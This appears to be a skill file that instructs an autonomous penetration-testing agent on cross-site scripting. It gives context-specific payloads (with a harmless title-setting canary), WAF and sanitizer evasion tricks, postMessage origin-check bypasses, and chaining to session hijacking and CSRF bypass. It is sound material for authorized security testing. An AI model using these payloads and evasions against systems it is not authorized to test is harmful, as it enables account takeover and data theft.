---
name: xss
description: Cross-Site Scripting (XSS) testing covering reflected, stored, DOM-based, CSP bypasses, and browser validation
---

# Cross-Site Scripting (XSS) Specialist Playbook

Cross-Site Scripting occurs when untrusted input is interpreted as executable code in a victim's
browser context. As an autonomous penetration testing agent, your objective is to prove
uncontrolled client-side script execution or high-impact DOM manipulation with deterministic
evidence, while avoiding false positives from harmless reflections or unexploited markup.

## Core Rules for the Agent

1. **Never Rely on Unverified `alert(1)` in Headless Mode**:
   Headless Chromium (`agent-browser`) auto-dismisses JavaScript dialogs (`alert`, `confirm`,
   `prompt`). An unobserved `alert(1)` will not prove vulnerability. You MUST use DOM-observable
   side effects:
   - `document.title = 'METIS_XSS_VERIFIED'`
   - `window.__metis_xss = 1`
   - `document.body.setAttribute('data-metis-xss', 'confirmed')`
   - Console logging observed via browser console events.
2. **Distinguish HTML Reflection from Script Execution**:
   Reflecting `<tag>` characters is HTML injection, not XSS, unless the browser parses and
   executes active scripts or dangerous handlers (`onload`, `onerror`, `onfocus`). Always prove
   actual JavaScript execution or document the exact security barrier (such as CSP) blocking it.
3. **Capture Exact Evidence**:
   - For **Reflected XSS**: Caido request ID (`repeat_request`) + rendered DOM snapshot or console
     log from `agent-browser`.
   - For **Stored XSS**: Caido request ID storing the payload + second authenticated session
     rendering the stored payload in `agent-browser`.
   - For **DOM XSS**: Navigation URL + execution trace in `agent-browser`.

---

## 1. Attack Surface & Context Classification

Inspect every reflected or rendered input parameter and classify the exact syntactic context:

1. **HTML Body Context** (e.g. `<div>USER_INPUT</div>`):
   - Characters to break out: `< >`
   - Test payloads: `<svg onload=document.title='METIS_XSS_VERIFIED'>`,
     `<img src=x onerror=document.title='METIS_XSS_VERIFIED'>`.
   - Evasion when spaces are filtered: `<svg/onload=document.title='METIS_XSS_VERIFIED'>`.
2. **Quoted Attribute Context** (e.g. `<input type="text" value="USER_INPUT">`):
   - Characters to break out: `" ' >`
   - Test payloads: `" onfocus="document.title='METIS_XSS_VERIFIED'" autofocus="`,
     `" onmouseover="document.title='METIS_XSS_VERIFIED'`.
   - If quotes are HTML-entity encoded, check if the attribute itself is an active handler or
     URL (`href="USER_INPUT"`, `src="USER_INPUT"`).
3. **JavaScript String Context** (e.g. `<script>var name = 'USER_INPUT';</script>`):
   - Characters to break out: `' " \ </script>`
   - Direct script breakout: `</script><svg onload=document.title='METIS_XSS_VERIFIED'>`.
   - Inline script escape: `'-document.title='METIS_XSS_VERIFIED'-'` or
     `';document.title='METIS_XSS_VERIFIED';//`.
4. **JavaScript Template Literal Context** (e.g. `` var msg = `Hello ${USER_INPUT}`; ``):
   - Injected expression: `${document.title='METIS_XSS_VERIFIED'}`.
5. **URL Context** (e.g. `<a href="USER_INPUT">`, `location.href = USER_INPUT`):
   - Test payload: `javascript:document.title='METIS_XSS_VERIFIED'`.
   - Check if pseudo-protocols (`javascript:`, `data:`) are stripped or filtered.

---

## 2. Detection & Validation Methodology

### Step 1: Probe Reflection and Character Filtering
Inject a harmless canary string containing syntactic delimiters to test server-side filtering:

```text
metis"'>}{<()~;
```

Inspect the response body using Caido (`view_request` or `repeat_request`):
- Are `<`, `>`, `"`, `'`, or `;` reflected verbatim?
- Are they converted to HTML entities (`&lt;`, `&gt;`, `&quot;`, `&#39;`)?
- Are backslashes added (e.g. `\'`, `\"`)?

### Step 2: Context-Aware Payload Construction
Based on the unescaped characters, inject the minimal non-destructive canary:

- If `< >` unescaped: `<svg onload=document.title='METIS_XSS_VERIFIED'>`
- If `"` unescaped in attribute: `" autofocus onfocus="document.title='METIS_XSS_VERIFIED'`
- If inside inline script: `';document.title='METIS_XSS_VERIFIED';//`
- If quotes filtered but backticks allowed in JS: `${document.title='METIS_XSS_VERIFIED'}`

### Step 3: Browser Validation with `agent-browser`
Never conclude XSS solely from viewing raw HTTP response text. Navigate to the injected URL
using `agent-browser`:

1. Open the URL or trigger the action in `agent-browser`.
2. Evaluate the DOM state or inspect `document.title`:
   - Check if `document.title` equals `'METIS_XSS_VERIFIED'`.
   - Or evaluate `window.__metis_xss` in the browser session.
3. Check browser console logs for script execution or CSP violations.

### Step 4: Stored XSS Cross-Session Verification
When user input is persisted in a database (e.g. comments, profiles, issue tickets):

1. **Submit Payload as Attacker**:
   Send the storage request using User A's session via Caido `repeat_request`.
2. **Access Page as Victim**:
   Switch to User B's session in `agent-browser` (or an unauthenticated visitor session).
3. **Confirm Execution**:
   Verify that `document.title='METIS_XSS_VERIFIED'` or console logs fire in User B's browser.
4. Record both HTTP requests (injection request + rendering request) for the report.

### Step 5: DOM-Based XSS & Client-Side Path Traversal (CSPT)
Inspect client-side JavaScript for dangerous sinks fed by untrusted sources:

- **Sources**: `location.search`, `location.hash`, `location.pathname`, `document.referrer`,
  `window.name`, `postMessage`.
- **Sinks**: `innerHTML`, `outerHTML`, `document.write`, `eval()`, `setTimeout(string)`,
  `v-html`, `dangerouslySetInnerHTML`.
- **CSPT Sink Detection**:
  If JavaScript interpolates `location.pathname` or URL search params into a dynamic API fetch:
  ```javascript
  fetch('/api/v1/user/' + id).then(r => r.json()).then(data => el.innerHTML = data.bio);
  ```
  Check if `id` allows directory traversal (`../../other_api`). Record a `cspt_sink` via
  `record_primitive(type="cspt_sink")` and test whether pointing the fetch to an attacker-
  controlled profile or open redirect feeds unsanitized markup into `innerHTML`.

---

## 3. Autonomous Metis Tool Orchestration for XSS in Mature Programs

In enterprise targets, edge WAFs inspect request parameters for `<script>`, `onerror`, and `onload` tokens. Autonomous agents must systematically invoke client-side analysis and mutation engines.

### 1. Client-Side JavaScript Route & Sink Extraction
Do not audit DOM XSS manually line by line:
- Fetch all compiled script bundles referenced in the target page.
- Call `extract_endpoints_from_js(js_content=bundle_code)` to automatically extract:
  - Client-side routes reading from `location.hash` or `location.search`.
  - DOM sink references (`innerHTML`, `dangerouslySetInnerHTML`, `v-html`).
  - Query parameters reflected in client-side templates.

### 2. Autonomous WAF Evasion Engine
When `repeat_request` returns `blocked_by_waf: true` or a `403 Forbidden` response:
- Immediately invoke `generate_waf_evasion_variants`:
  ```json
  generate_waf_evasion_variants(
    payload="<svg onload=document.title='METIS_XSS_VERIFIED'>",
    vulnerability_type="xss"
  )
  ```
- Replay the returned variants:
  - **Tag-Free & Event Handler Permutations**: `<img src=x onerror=document.title='METIS_XSS_VERIFIED'>`
  - **Parentheses-Free Execution**: `<svg onload="window['document']['title']='METIS_XSS_VERIFIED'">`
  - **Slash Delimiters**: `<svg/onload=document.title='METIS_XSS_VERIFIED'>`
  - **Unicode/HTML Entity Escapes**: Attribute-context entity encoding (`&#x6a;&#x61;&#x76;&#x61;...`)

### 3. HTTP Zonal Transmutation
- When stored XSS payloads in JSON profiles/comments are blocked by JSON WAF inspection:
  - Invoke `repeat_request(request_id, modifications={"transmute_zone": "multipart"})`.
  - Transmuting the JSON request into multipart form data routes the payload through alternate backend deserializers, frequently bypassing edge signature filters while persisting the unescaped script tag in the database.

---

## 4. Defense Evasion & Modern Framework Nuances

### Out-of-the-Box Thinking (XBOW Methodology)
Autonomous agents that discover high-impact XSS bugs look beyond direct `<script>` tag reflections. High-value targets require probing for DOM flows, client prototype pollution, and messaging vulnerabilities:

1. **Client-Side Prototype Pollution (CSPP) to DOM XSS**:
   - Query parameters or JSON request bodies that populate frontend state can pollute `Object.prototype`.
   - Probes: `?__proto__[src]=data:...`, `?__proto__[url]=javascript:...`, `?constructor[prototype][src]=...`.
   - Look for gadget chains in libraries like jQuery (`$.getScript`), Lodash (`template`), or DataTables. If `__proto__` is reflected into global object properties, test for DOM XSS escalation.

2. **`postMessage` Handler Auditing & Relay Exploitation**:
   - Inspect captured JS bundles or source maps using `extract_endpoints_from_js` and `harvest_source_maps` for `dom_xss_sinks` and `postmessage_handlers`.
   - **Missing Origin Check**: If `addEventListener("message", ...)` processes `event.data` without checking `event.origin`, embed an `iframe` with `postMessage()` to pass crafted malicious payloads into client sinks (`eval`, `innerHTML`, `location.href`).
   - **Loose Regex Check**: Checks like `event.origin.indexOf("example.com") !== -1` or `.endsWith("example.com")` can be bypassed via `https://attacker-example.com` or `https://example.com.attacker.com`.

3. **DOM XSS Sink & Source Tracing**:
   - Correlate tainted sources (`location.search`, `location.hash`, `document.referrer`, `window.name`, `event.data`) with execution sinks (`innerHTML`, `outerHTML`, `eval()`, `document.write()`, `location.href`).
   - Use `agent-browser` to navigate with hash-based or query-based payloads and inspect the DOM or console events.

4. **Mutation XSS (mXSS) via Namespace Switching**:
   - Modern sanitizers (DOMPurify, framework HTML filters) parse markup in the HTML namespace.
   - Injecting SVG or MathML elements (`<math><mtext><table><mglyph><style><img src=x onerror=...>`, `<svg><script>...`) forces the browser parser to toggle namespaces, triggering mXSS where the sanitized output re-mutates into executable scripts upon DOM insertion.

### Modern Single-Page Applications (React, Vue, Angular)
- **React**: React automatically escapes strings rendered in JSX (`<div>{name}</div>`).
  Look specifically for `dangerouslySetInnerHTML={{ __html: user_input }}` or `href` attributes
  bound to user input (`<a href={user_link}>`).
- **Vue**: Sinks occur in `v-html="user_content"` or server-side hydration mismatches.
- **Angular**: Expression injection in legacy versions (`{{constructor.constructor('...')()}}`)
  or improper use of `$sce.trustAsHtml()`.

### Content Security Policy (CSP) Assessment
Check response headers for `Content-Security-Policy`:
- If `script-src` includes `'unsafe-inline'` without a valid nonce or hash: Inline scripts execute.
- If nonces are used: Check whether nonces are static/reused across HTTP requests.
- If `unsafe-eval` is present: Gadgets leveraging `eval()` or `setTimeout(string)` succeed.
- If JSONP endpoints or CDN domains (e.g. `cdnjs.cloudflare.com`) are allowed: Probe for known
  gadget libraries.
- If CSP blocks execution: Do not report high/critical XSS. Report HTML Injection with appropriate
  severity (Low/Medium) detailing that CSP effectively mitigates script execution.

---

## 4. Exploitation & Chaining

1. **XSS to Account Takeover (Session Hijacking)**:
   If session tokens are stored in `localStorage` or non-`HttpOnly` cookies, XSS allows reading
   the session credentials.
2. **XSS to CSRF (Bypassing Anti-CSRF Tokens)**:
   Because XSS runs within the victim's origin, the script can issue a `fetch()` request to read
   the victim's anti-CSRF token from the DOM and immediately execute privileged state-changing
   actions (e.g. updating victim's email or password).
3. **CSPT + XSS Chaining**:
   Use `synthesize_attack_chains` to link a `cspt_sink` with a user-controlled API endpoint.

---

## 5. Verification Checklist Before Reporting

Before calling `create_vulnerability_report`, ensure your proof meets the highest standards:

- [ ] **Exact Injection Vector**: Specify whether it is Reflected, Stored, or DOM-based XSS.
- [ ] **DOM Execution Evidence**: Include proof of script execution in `agent-browser` (e.g.
      `document.title='METIS_XSS_VERIFIED'` or console logs), not just raw HTML reflection.
- [ ] **Affected Context**: Clearly state the sink (`HTML body`, `attribute`, `script`, `DOM`).
- [ ] **CSP Status**: State whether CSP was absent, bypassed, or what directives were analyzed.
- [ ] **HTTP Exchange IDs**: Attach Caido exchange IDs (`http_exchange_ids=[...]`).
- [ ] **CWE Tagging**: Set `cwe="CWE-79"`.
